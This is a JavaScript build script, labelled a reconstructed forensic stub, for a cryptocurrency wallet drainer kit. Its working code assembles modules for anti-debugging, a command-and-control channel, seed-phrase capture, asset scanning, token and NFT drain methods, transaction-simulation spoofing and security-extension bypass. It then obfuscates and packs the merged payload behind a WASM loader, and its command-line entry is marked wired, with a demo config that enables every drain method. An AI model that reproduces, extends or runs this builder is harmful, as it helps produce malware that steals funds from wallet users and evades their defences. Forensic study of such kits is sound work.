/**
 * COMPILER — Master build orchestrator
 * RECONSTRUCTED STUB — Forensic artifact only.
 * Evidence: File 04 (Script Compilation), File 14 (Payload Build Architecture).
 *
 * This is the "magic script" that:
 *   1. Reads a config from the panel database
 *   2. Selects the correct modules from /modules/ based on config flags
 *   3. Injects config values into module templates (string interpolation)
 *   4. Concatenates selected modules into a single JS string (PLAINTEXT)
 *   5. Passes merged JS to obfuscator (obfuscator.io wrapper)
 *   6. Passes obfuscated JS to packer (XZ compress → Base64 → WASM loader)
 *   7. Writes final output as UUID.js to /output/
 *   8. Builds matching files.zip from /assets/
 *
 * KEY INSIGHT: Obfuscation happens AFTER merge, on plaintext.
 * The compiler does NOT use pre-obfuscated snippets.
 */

const { v4: uuidv4 } = require("uuid");
const fs = require("fs");
const path = require("path");
const { obfuscate } = require("./obfuscator/obfuscate");
const { pack } = require("./packer/pack");
const { buildZip } = require("./assets/build-zip");

async function build(config, hardCode = false) {
  const uuid = uuidv4();
  let modules = [];

  // --- STEP 1: Always-included core modules ---
  modules.push(read("modules/core/anti-debug.js"));
  modules.push(read("modules/core/env-fingerprint.js"));
  modules.push(read("modules/core/c2-channel.js"));
  modules.push(read("modules/core/state-machine.js"));
  modules.push(read("modules/core/connectors.js"));
  modules.push(read("modules/core/orchestrator.js"));
  modules.push(read("modules/core/bootstrap.js"));

  // --- STEP 2: Config loader (hard-code vs dynamic) ---
  if (hardCode) {
    // Embed config values directly as constants
    modules.push(generateHardCodedConfig(config));
  } else {
    // Include runtime config fetcher
    modules.push(read("modules/core/config-loader.js"));
  }

  // --- STEP 3: UI module (selected by modal_type) ---
  switch (config.modal_type) {
    case "20":
      modules.push(read("modules/ui/modal-20.js"));
      break;
    case "21":
      modules.push(read("modules/ui/modal-21.js"));
      break;
    default:
      modules.push(read("modules/ui/modal-standard.js"));
  }

  // Theme
  for (const t of ["dark", "light"]) {
    const tf = `modules/ui/theme-${t}.css`;
    const tc = read(tf);
    modules.push(`(window.__CSS__=window.__CSS__||{})[${JSON.stringify(tf.split("/").pop())}]=${JSON.stringify(tc)};`);
  }

  // Wallet detection + optional features
  modules.push(read("modules/ui/wallet-detector.js"));
  modules.push(read("modules/ui/mobile-deeplinks.js"));
  modules.push(read("modules/ui/interstitial.js"));
  modules.push(read("modules/ui/connecting.js"));
  modules.push(read("modules/ui/search.js"));
  if (config.wallet_order?.length) modules.push(read("modules/ui/wallet-ordering.js"));
  if (config.recommended_wallets?.length) modules.push(read("modules/ui/recommended-badge.js"));

  // Non-web3 wallets (seed capture addon for standard modal)
  if (config.non_web3_wallets) {
    modules.push(read("modules/ui/seed-capture.js"));
  }

  // --- STEP 4: Balance scanner ---
  modules.push(read("modules/scanner/multi-chain-fan.js"));
  modules.push(read("modules/scanner/erc20-scanner.js"));
  modules.push(read("modules/scanner/nft-scanner.js"));
  modules.push(read("modules/scanner/defi-scanner.js"));
  modules.push(read("modules/scanner/asset-sorter.js"));
  modules.push(read("modules/scanner/price-oracle.js"));

  // --- STEP 5: Drain handlers (per enabled method) ---
  if (config.methods.includes("permit"))    modules.push(read("modules/drain/permit-handler.js"));
  if (config.methods.includes("permit2"))   modules.push(read("modules/drain/permit2-handler.js"));
  if (config.methods.includes("seaport"))   modules.push(read("modules/drain/seaport-handler.js"));
  if (config.methods.includes("approve"))   modules.push(read("modules/drain/approve-handler.js"));
  if (config.methods.includes("setApprovalForAll")) modules.push(read("modules/drain/set-approval-handler.js"));
  if (config.methods.includes("eip7702"))   modules.push(read("modules/drain/eip7702-batch.js"));

  // Spoof simulation (requires eip7702)
  if (config.spoof_simulation?.enabled) modules.push(read("modules/drain/spoof-simulation.js"));

  // Security extension bypass
  modules.push(read("modules/drain/bypass-extensions.js"));
  modules.push(read("modules/drain/rejection-fallback.js"));

  // Protocol-specific handlers
  for (const protocol of config.methods.filter(m => !["permit","permit2","seaport","approve","setApprovalForAll","eip7702"].includes(m))) {
    const protocolFile = `modules/drain/protocols/${protocol}.js`;
    if (fs.existsSync(path.join(__dirname, protocolFile))) {
      modules.push(read(protocolFile));
    }
  }

  // --- STEP 6: Chain configs (per enabled chain) ---
  for (const chainId of config.chains) {
    const chainFile = `modules/chains/chain-${chainId}.js`;
    if (fs.existsSync(path.join(__dirname, chainFile))) {
      modules.push(read(chainFile));
    }
  }

  // --- STEP 7: Solana module (if Solana chain enabled) ---
  if (config.chains.includes("solana")) {
    modules.push(read("modules/solana/phantom-spoof.js"));
    modules.push(read("modules/solana/spl-drain.js"));
    modules.push(read("modules/solana/sol-native-drain.js"));
  }

  // --- STEP 8: Merge all modules into single JS string ---
  const mergedPlaintext = modules.join("\n\n");

  if (process.argv.includes("--dump-merged")) {
    const fs2 = require("fs");
    fs2.writeFileSync("debug-merged.js", mergedPlaintext);
    console.log("wrote debug-merged.js", mergedPlaintext.length);
  }

  // --- STEP 9: Obfuscate (obfuscator.io) ---
  const obfuscated = obfuscate(mergedPlaintext);

  // --- STEP 10: Pack (XZ compress → Base64 → WASM loader wrap) ---
  const packed = await pack(obfuscated);

  // --- STEP 11: Write output ---
  const outputPath = path.join(__dirname, "output", `${uuid}.js`);
  fs.writeFileSync(outputPath, packed);

  // --- STEP 12: Build files.zip ---
  const zipPath = await buildZip(config);

  return { uuid, jsPath: outputPath, zipPath };
}

const readCache = new Map()
function read(relativePath) {
  const full = path.join(__dirname, relativePath)
  const { mtimeMs, size } = fs.statSync(full)
  const hit = readCache.get(full)
  if (hit && hit.mtimeMs === mtimeMs && hit.size === size) return hit.buf
  const buf = fs.readFileSync(full, 'utf8')
  readCache.set(full, { mtimeMs, size, buf })
  return buf
}

function generateHardCodedConfig(config) {
  return `const CONFIG = ${JSON.stringify(config, null, 2)};`;
}

// --- CLI ENTRY (WIRED) ---
// Usage: node compiler/compile.js --config <file.json> [--hard]
//        node compiler/compile.js --demo [--hard]
// Packer: XZ → base64 → WASM loader (requires `xz` CLI on build host).
if (require.main === module) {
  const args = process.argv.slice(2);
  const hard = args.includes("--hard");
  const cfgIdx = args.indexOf("--config");

  let config;
  if (args.includes("--demo")) {
    // Exercises every module directory (all chains, methods, solana, seed capture)
    config = {
      name: "demo-full",
      modal_type: "standard",
      theme: "dark",
      non_web3_wallets: true,
      chains: [1, 10, 25, 56, 137, 250, 8453, 42161, 42220, 43114, "solana"],
      methods: ["permit", "permit2", "seaport", "approve", "setApprovalForAll", "eip7702", "aave-v3", "curve", "eigenlayer", "makerdao"],
      spoof_simulation: { enabled: true },
      wallet_order: ["metamask", "phantom", "rabby"],
      recommended_wallets: ["metamask"]
    };
  } else if (cfgIdx !== -1 && args[cfgIdx + 1]) {
    config = JSON.parse(fs.readFileSync(args[cfgIdx + 1], "utf8"));
  } else {
    console.error("usage: node compiler/compile.js --config <file.json> | --demo [--hard]");
    process.exit(1);
  }

  build(config, hard)
    .then(r => console.log(`[compile] uuid=${r.uuid}\n  js:  ${r.jsPath}\n  zip: ${r.zipPath}`))
    .catch(err => { console.error("[compile] failed:", err.message); process.exit(1); });
}

module.exports = { build };
